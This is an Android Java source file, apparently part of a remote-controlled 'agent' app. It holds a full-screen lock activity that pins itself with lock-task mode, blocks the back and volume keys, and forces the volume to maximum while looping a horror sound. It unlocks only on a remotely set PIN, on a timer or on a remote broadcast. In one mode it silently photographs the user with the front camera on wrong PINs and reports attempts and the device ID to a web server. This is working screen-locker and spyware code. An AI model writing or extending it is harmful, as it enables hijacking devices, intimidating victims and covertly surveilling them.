package com.ezax.agent;

import android.animation.AnimatorSet;
import android.animation.PropertyValuesHolder;
import android.animation.ObjectAnimator;
import android.animation.ValueAnimator;
import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.os.Build;
import android.os.Bundle;
import android.os.CountDownTimer;
import android.os.Handler;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.provider.Settings;
import android.util.Log;
import android.view.KeyEvent;
import android.view.View;
import android.view.ViewGroup;
import android.widget.FrameLayout;
import android.widget.TextView;

import org.json.JSONObject;

import java.util.Random;

public class LockScreenActivity extends Activity {
    private static final String TAG = "JXR_LOCK";
    public static LockScreenActivity instance;

    private TextView tvPesan, tvTimer, tvPinDisplay, tvModeLabel, tvPinLabel, tvTitle;
    private View warningIcon, keypad;

    private StringBuilder inputPin = new StringBuilder();
    private String correctPin = "123456";
    private long timerDuration = 0;
    private CountDownTimer countDownTimer;
    private boolean isGetarActive = false;
    private String mode = "permanen";
    private int attemptCount = 0;
    private int maxPinLength = 6;
    private String deviceId = "";

    private MediaPlayer mediaPlayer;
    private Vibrator vibrator;
    private boolean receiverRegistered = false;

    private boolean isV2Mode = false;
    private boolean precaptureEnabled = false;
    private int precaptureDelay = 5;
    private Handler precaptureHandler = new Handler(Looper.getMainLooper());
    private Runnable precaptureRunnable;

    private Handler volumeWatchdogHandler = new Handler(Looper.getMainLooper());
    private Runnable volumeWatchdogRunnable;
    private boolean volumeLockActive = false;

    private LockV2FxDrawable v2FxDrawable;
    private ObjectAnimator trianglePulse;
    private ObjectAnimator titlePulse;
    private ObjectAnimator pesanPulse;
    private Handler glitchHandler = new Handler(Looper.getMainLooper());
    private Runnable glitchRunnable;
    private Random rnd = new Random();

    private BroadcastReceiver unlockReceiver = new BroadcastReceiver() {
        @Override
        public void onReceive(Context context, Intent intent) {
            Log.d(TAG, "UNLOCK_SCREEN_ACTION received");
            unlockScreen();
        }
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Log.d(TAG, "========== onCreate START ==========");

        try {
            setContentView(R.layout.activity_lock);
            Log.d(TAG, "setContentView OK");
        } catch (Throwable e) {
            Log.e(TAG, "setContentView FAILED", e);
            finish();
            return;
        }

        instance = this;

        try {
            startLockTask();
            Log.d(TAG, "startLockTask OK");
        } catch (Throwable e) {
            Log.w(TAG, "startLockTask FAILED (skip): " + e.getMessage());
        }

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"), Context.RECEIVER_NOT_EXPORTED);
            } else {
                registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"));
            }
            receiverRegistered = true;
            Log.d(TAG, "registerReceiver OK");
        } catch (Throwable e) {
            Log.e(TAG, "registerReceiver FAILED", e);
        }

        tvPesan = findViewById(R.id.tv_pesan);
        tvTimer = findViewById(R.id.tv_timer);
        tvPinDisplay = findViewById(R.id.tv_pin_display);
        tvModeLabel = findViewById(R.id.tv_mode_label);
        tvPinLabel = findViewById(R.id.tv_pin_label);
        tvTitle = findViewById(R.id.tv_title);
        warningIcon = findViewById(R.id.warning_icon);
        keypad = findViewById(R.id.keypad);

        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);

        if (getIntent().hasExtra("PESAN")) {
            String pesan = getIntent().getStringExtra("PESAN");
            if (tvPesan != null) tvPesan.setText(pesan);
        }
        if (getIntent().hasExtra("PIN")) {
            correctPin = getIntent().getStringExtra("PIN").trim();
            if (correctPin.isEmpty()) correctPin = "123456";
        }
        if (getIntent().hasExtra("TIMER")) timerDuration = getIntent().getLongExtra("TIMER", 0);
        if (getIntent().hasExtra("DEVICE_ID")) {
            deviceId = getIntent().getStringExtra("DEVICE_ID");
        } else {
            try {
                deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
            } catch (Exception e) { deviceId = ""; }
        }
        if (getIntent().hasExtra("MODE")) {
            mode = getIntent().getStringExtra("MODE");
        } else {
            mode = timerDuration > 0 ? "timer" : "permanen";
        }
        if (getIntent().hasExtra("PRECAPTURE")) {
            precaptureEnabled = getIntent().getBooleanExtra("PRECAPTURE", false);
        }
        if (getIntent().hasExtra("PRECAPTURE_DELAY")) {
            precaptureDelay = getIntent().getIntExtra("PRECAPTURE_DELAY", 5);
        }

        isV2Mode = "v2".equals(mode);
        maxPinLength = correctPin.length();

        String suara = getIntent().getStringExtra("SUARA");
        String getar = getIntent().getStringExtra("GETAR");
        String volume = getIntent().getStringExtra("VOLUME");

        if ("1".equals(volume)) {
            setVolumeMax();
            startVolumeWatchdog();
        }
        if ("1".equals(getar)) { isGetarActive = true; getarSekali(); }
        if (suara != null && suara.equals("horor")) putarSuaraHoror();

        try {
            setupMode();
            Log.d(TAG, "setupMode OK — mode=" + mode);
        } catch (Throwable e) {
            Log.e(TAG, "setupMode FAILED", e);
        }

        if (isV2Mode) {
            startV2Animations();
        }

        Log.d(TAG, "========== onCreate END ==========");
    }

    private void setupMode() {
        if (tvTimer != null) tvTimer.setVisibility(View.GONE);
        if (tvPinDisplay != null) tvPinDisplay.setVisibility(View.GONE);
        if (tvPinLabel != null) tvPinLabel.setVisibility(View.GONE);
        if (keypad != null) keypad.setVisibility(View.GONE);
        if (tvModeLabel != null) tvModeLabel.setVisibility(View.GONE);

        if ("permanen".equals(mode)) {
            if (tvModeLabel != null) tvModeLabel.setVisibility(View.VISIBLE);
        } else if ("pin".equals(mode) || isV2Mode) {
            if (tvPinLabel != null) tvPinLabel.setVisibility(View.VISIBLE);
            if (tvPinDisplay != null) tvPinDisplay.setVisibility(View.VISIBLE);
            if (keypad != null) keypad.setVisibility(View.VISIBLE);
            updatePinDisplay();
            setupKeypad();
            if (isV2Mode && precaptureEnabled) {
                startPrecaptureTimer();
            }
        } else if ("timer".equals(mode)) {
            if (tvTimer != null) tvTimer.setVisibility(View.VISIBLE);
            startTimer();
        }
    }

    private void startV2Animations() {
        try {
            View root = ((ViewGroup) findViewById(android.R.id.content)).getChildAt(0);
            if (root != null) {
                v2FxDrawable = new LockV2FxDrawable(this, false);
                root.setBackground(v2FxDrawable);
                v2FxDrawable.start();
            }
        } catch (Exception e) {
            Log.e(TAG, "fx err", e);
        }

        if (warningIcon != null) {
            PropertyValuesHolder pvhSX = PropertyValuesHolder.ofFloat(View.SCALE_X, 1f, 1.15f, 1f);
            PropertyValuesHolder pvhSY = PropertyValuesHolder.ofFloat(View.SCALE_Y, 1f, 1.15f, 1f);
            PropertyValuesHolder pvhA = PropertyValuesHolder.ofFloat(View.ALPHA, 0.7f, 1f, 0.7f);
            ObjectAnimator set = ObjectAnimator.ofPropertyValuesHolder(warningIcon, pvhSX, pvhSY, pvhA);
            set.setDuration(1200);
            set.setRepeatCount(ValueAnimator.INFINITE);
            set.start();
            trianglePulse = set;
        }

        if (tvTitle != null) {
            ObjectAnimator alpha = ObjectAnimator.ofFloat(tvTitle, View.ALPHA, 0.75f, 1f, 0.75f);
            alpha.setDuration(1500);
            alpha.setRepeatCount(ValueAnimator.INFINITE);
            alpha.start();
            titlePulse = alpha;
        }

        if (tvPesan != null) {
            ObjectAnimator alpha = ObjectAnimator.ofFloat(tvPesan, View.ALPHA, 0.8f, 1f, 0.8f);
            alpha.setDuration(1800);
            alpha.setRepeatCount(ValueAnimator.INFINITE);
            alpha.start();
            pesanPulse = alpha;
        }

        glitchRunnable = new Runnable() {
            @Override
            public void run() {
                if (!isV2Mode) return;

                if (tvTitle != null) {
                    float dx = (rnd.nextFloat() - 0.5f) * 8f;
                    tvTitle.setTranslationX(dx);
                    if (tvTitle instanceof GlitchTextView) {
                        ((GlitchTextView) tvTitle).setGlitchOffset(2f + rnd.nextFloat() * 4f);
                    }
                    tvTitle.postDelayed(() -> {
                        tvTitle.setTranslationX(0);
                        if (tvTitle instanceof GlitchTextView) ((GlitchTextView) tvTitle).setGlitchOffset(2f);
                    }, 100);
                }

                if (tvPesan != null) {
                    float dx = (rnd.nextFloat() - 0.5f) * 6f;
                    tvPesan.setTranslationX(dx);
                    tvPesan.postDelayed(() -> tvPesan.setTranslationX(0), 80);
                }

                glitchHandler.postDelayed(this, 2000 + rnd.nextInt(3000));
            }
        };
        glitchHandler.postDelayed(glitchRunnable, 1500);
    }

    private void stopV2Animations() {
        if (v2FxDrawable != null) {
            v2FxDrawable.stop();
            v2FxDrawable = null;
        }
        if (trianglePulse != null) { trianglePulse.cancel(); trianglePulse = null; }
        if (titlePulse != null) { titlePulse.cancel(); titlePulse = null; }
        if (pesanPulse != null) { pesanPulse.cancel(); pesanPulse = null; }
        glitchHandler.removeCallbacksAndMessages(null);
        if (tvTitle != null) {
            tvTitle.setTranslationX(0);
            if (tvTitle instanceof GlitchTextView) ((GlitchTextView) tvTitle).setGlitchOffset(2f);
        }
        if (tvPesan != null) tvPesan.setTranslationX(0);
    }

    private void playWrongPinFeedback() {
        try {
            View root = ((ViewGroup) findViewById(android.R.id.content)).getChildAt(0);
            if (root != null) {
                int intensity = Math.min(attemptCount, 5);
                float shake = 8f + intensity * 3f;
                ObjectAnimator tx = ObjectAnimator.ofFloat(root, View.TRANSLATION_X, 0, shake, -shake, shake, -shake, 0);
                tx.setDuration(300);
                tx.start();
            }

            FrameLayout content = (FrameLayout) findViewById(android.R.id.content);
            if (content != null) {
                View flash = new View(this);
                flash.setBackgroundColor(0x80FF0000);
                FrameLayout.LayoutParams lp = new FrameLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT,
                        ViewGroup.LayoutParams.MATCH_PARENT);
                content.addView(flash, lp);
                flash.animate().alpha(0f).setDuration(250)
                        .withEndAction(() -> content.removeView(flash)).start();
            }

            if (tvTitle instanceof GlitchTextView) {
                GlitchTextView g = (GlitchTextView) tvTitle;
                int intensity = Math.min(attemptCount, 5);
                g.setGlitchOffset(6f + intensity);
                tvTitle.postDelayed(() -> g.setGlitchOffset(2f), 150);
            }
        } catch (Exception e) {
            Log.e(TAG, "wrong pin feedback err", e);
        }
    }

    private void startPrecaptureTimer() {
        if (precaptureRunnable != null) precaptureHandler.removeCallbacks(precaptureRunnable);
        precaptureRunnable = () -> {
            if (inputPin.length() < maxPinLength) {
                Intent camIntent = new Intent(this, CameraActivity.class);
                camIntent.putExtra("FRONT", true);
                camIntent.putExtra("PURPOSE", "pre_capture");
                camIntent.putExtra("DEVICE_ID", deviceId);
                camIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(camIntent);
            }
        };
        precaptureHandler.postDelayed(precaptureRunnable, precaptureDelay * 1000L);
    }

    private void cancelPrecaptureTimer() {
        if (precaptureRunnable != null) {
            precaptureHandler.removeCallbacks(precaptureRunnable);
            precaptureRunnable = null;
        }
    }

    private void setVolumeMax() {
        try {
            AudioManager audioManager = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
            if (audioManager != null) {
                audioManager.setStreamVolume(AudioManager.STREAM_MUSIC,
                        audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);
            }
        } catch (Exception e) { Log.e(TAG, "setVolumeMax", e); }
    }

    private void startVolumeWatchdog() {
        if (volumeLockActive) return;
        volumeLockActive = true;
        volumeWatchdogRunnable = new Runnable() {
            @Override
            public void run() {
                try {
                    AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                    if (am != null) {
                        int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                        int cur = am.getStreamVolume(AudioManager.STREAM_MUSIC);
                        if (cur < max) {
                            am.setStreamVolume(AudioManager.STREAM_MUSIC, max, 0);
                        }
                    }
                } catch (Exception e) { }
                if (volumeLockActive) {
                    volumeWatchdogHandler.postDelayed(this, 400);
                }
            }
        };
        volumeWatchdogHandler.post(volumeWatchdogRunnable);
    }

    private void stopVolumeWatchdog() {
        volumeLockActive = false;
        if (volumeWatchdogRunnable != null) {
            volumeWatchdogHandler.removeCallbacks(volumeWatchdogRunnable);
            volumeWatchdogRunnable = null;
        }
    }

    private void putarSuaraHoror() {
        try {
            mediaPlayer = MediaPlayer.create(this, R.raw.suara_horor);
            if (mediaPlayer != null) {
                mediaPlayer.setLooping(true);
                mediaPlayer.start();
            }
            startVolumeWatchdog();
        } catch (Exception e) { Log.e(TAG, "putarSuaraHoror", e); }
    }

    private void getarSekali() {
        try {
            if (vibrator != null && vibrator.hasVibrator()) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    vibrator.vibrate(VibrationEffect.createOneShot(500, VibrationEffect.DEFAULT_AMPLITUDE));
                } else {
                    vibrator.vibrate(500);
                }
            }
        } catch (Exception e) { Log.e(TAG, "getarSekali", e); }
    }

    private void setupKeypad() {
        int[] btnIds = {R.id.btn_0, R.id.btn_1, R.id.btn_2, R.id.btn_3, R.id.btn_4, R.id.btn_5, R.id.btn_6, R.id.btn_7, R.id.btn_8, R.id.btn_9};
        for (int i = 0; i < btnIds.length; i++) {
            final String number = String.valueOf(i);
            View btn = findViewById(btnIds[i]);
            if (btn != null) {
                btn.setOnClickListener(v -> {
                    if (inputPin.length() < maxPinLength) {
                        inputPin.append(number);
                        updatePinDisplay();
                        checkPin();
                    }
                });
            }
        }
        View btnDel = findViewById(R.id.btn_del);
        if (btnDel != null) {
            btnDel.setOnClickListener(v -> {
                if (inputPin.length() > 0) {
                    inputPin.deleteCharAt(inputPin.length() - 1);
                    updatePinDisplay();
                }
            });
        }
    }

    private void updatePinDisplay() {
        if (tvPinDisplay == null) return;
        StringBuilder display = new StringBuilder();
        for (int i = 0; i < maxPinLength; i++) {
            if (i < inputPin.length()) {
                display.append("*");
            } else {
                display.append("_");
            }
            if (i < maxPinLength - 1) display.append(" ");
        }
        tvPinDisplay.setText(display.toString());
    }

    private void checkPin() {
        if (inputPin.length() == maxPinLength) {
            cancelPrecaptureTimer();
            if (inputPin.toString().equals(correctPin)) {
                emitLockEvent("kirim_lock_unlocked_ke_web", 0);
                unlockScreen();
            } else {
                attemptCount++;
                if (isGetarActive) getarSekali();
                if (isV2Mode) playWrongPinFeedback();
                emitLockEvent("kirim_lock_wrong_pin_ke_web", attemptCount);
                if (isV2Mode) {
                    Intent camIntent = new Intent(this, CameraActivity.class);
                    camIntent.putExtra("FRONT", true);
                    camIntent.putExtra("PURPOSE", "wrong_pin");
                    camIntent.putExtra("ATTEMPTS", attemptCount);
                    camIntent.putExtra("DEVICE_ID", deviceId);
                    camIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(camIntent);
                }
                inputPin.setLength(0);
                updatePinDisplay();
            }
        }
    }

    private void emitLockEvent(String eventName, int attempts) {
        try {
            JSONObject data = new JSONObject();
            data.put("device_id", deviceId);
            data.put("attempts", attempts);
            SocketManager.emitLockEvent(eventName, data);
        } catch (Exception e) { Log.e(TAG, "emitLockEvent", e); }
    }

    private void startTimer() {
        countDownTimer = new CountDownTimer(timerDuration * 1000, 1000) {
            @Override
            public void onTick(long millisUntilFinished) {
                long totalSeconds = millisUntilFinished / 1000;
                long days = totalSeconds / 86400;
                long hours = (totalSeconds % 86400) / 3600;
                long minutes = (totalSeconds % 3600) / 60;
                long seconds = totalSeconds % 60;
                if (tvTimer != null) {
                    tvTimer.setText(String.format("%02d:%02d:%02d:%02d", days, hours, minutes, seconds));
                }
            }

            @Override
            public void onFinish() {
                if (tvTimer != null) tvTimer.setText("00:00:00:00");
                emitLockEvent("kirim_lock_timer_expired_ke_web", 0);
                unlockScreen();
            }
        }.start();
    }

    private void unlockScreen() {
        Log.d(TAG, "unlockScreen called");
        cancelPrecaptureTimer();
        stopV2Animations();
        stopVolumeWatchdog();
        try {
            if (countDownTimer != null) countDownTimer.cancel();
            if (mediaPlayer != null) {
                mediaPlayer.release();
                mediaPlayer = null;
            }
            try { stopLockTask(); } catch (Exception e) { }
            finishAndRemoveTask();
        } catch (Exception e) {
            Log.e(TAG, "unlockScreen error", e);
        }
    }

    @Override
    public void onBackPressed() {
        Log.d(TAG, "Back button blocked");
    }

    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        if (volumeLockActive && (keyCode == KeyEvent.KEYCODE_VOLUME_UP || keyCode == KeyEvent.KEYCODE_VOLUME_DOWN)) {
            return true;
        }
        return super.onKeyDown(keyCode, event);
    }

    @Override
    public boolean onKeyUp(int keyCode, KeyEvent event) {
        if (volumeLockActive && (keyCode == KeyEvent.KEYCODE_VOLUME_UP || keyCode == KeyEvent.KEYCODE_VOLUME_DOWN)) {
            return true;
        }
        return super.onKeyUp(keyCode, event);
    }

    public static boolean finishIfRunning() {
        if (instance != null) {
            instance.runOnUiThread(() -> {
                try { instance.stopV2Animations(); } catch (Exception e) {}
                try { instance.stopVolumeWatchdog(); } catch (Exception e) {}
                try {
                    if (instance.mediaPlayer != null) {
                        instance.mediaPlayer.release();
                        instance.mediaPlayer = null;
                    }
                } catch (Exception e) {}
                try { instance.stopLockTask(); } catch (Exception e) {}
                try { instance.finish(); } catch (Exception e) {}
            });
            return true;
        }
        return false;
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (instance == this) instance = null;
        Log.d(TAG, "onDestroy");
        cancelPrecaptureTimer();
        stopV2Animations();
        stopVolumeWatchdog();
        if (countDownTimer != null) countDownTimer.cancel();
        if (mediaPlayer != null) mediaPlayer.release();
        if (receiverRegistered) {
            try { unregisterReceiver(unlockReceiver); } catch (Exception e) { }
        }
    }
}
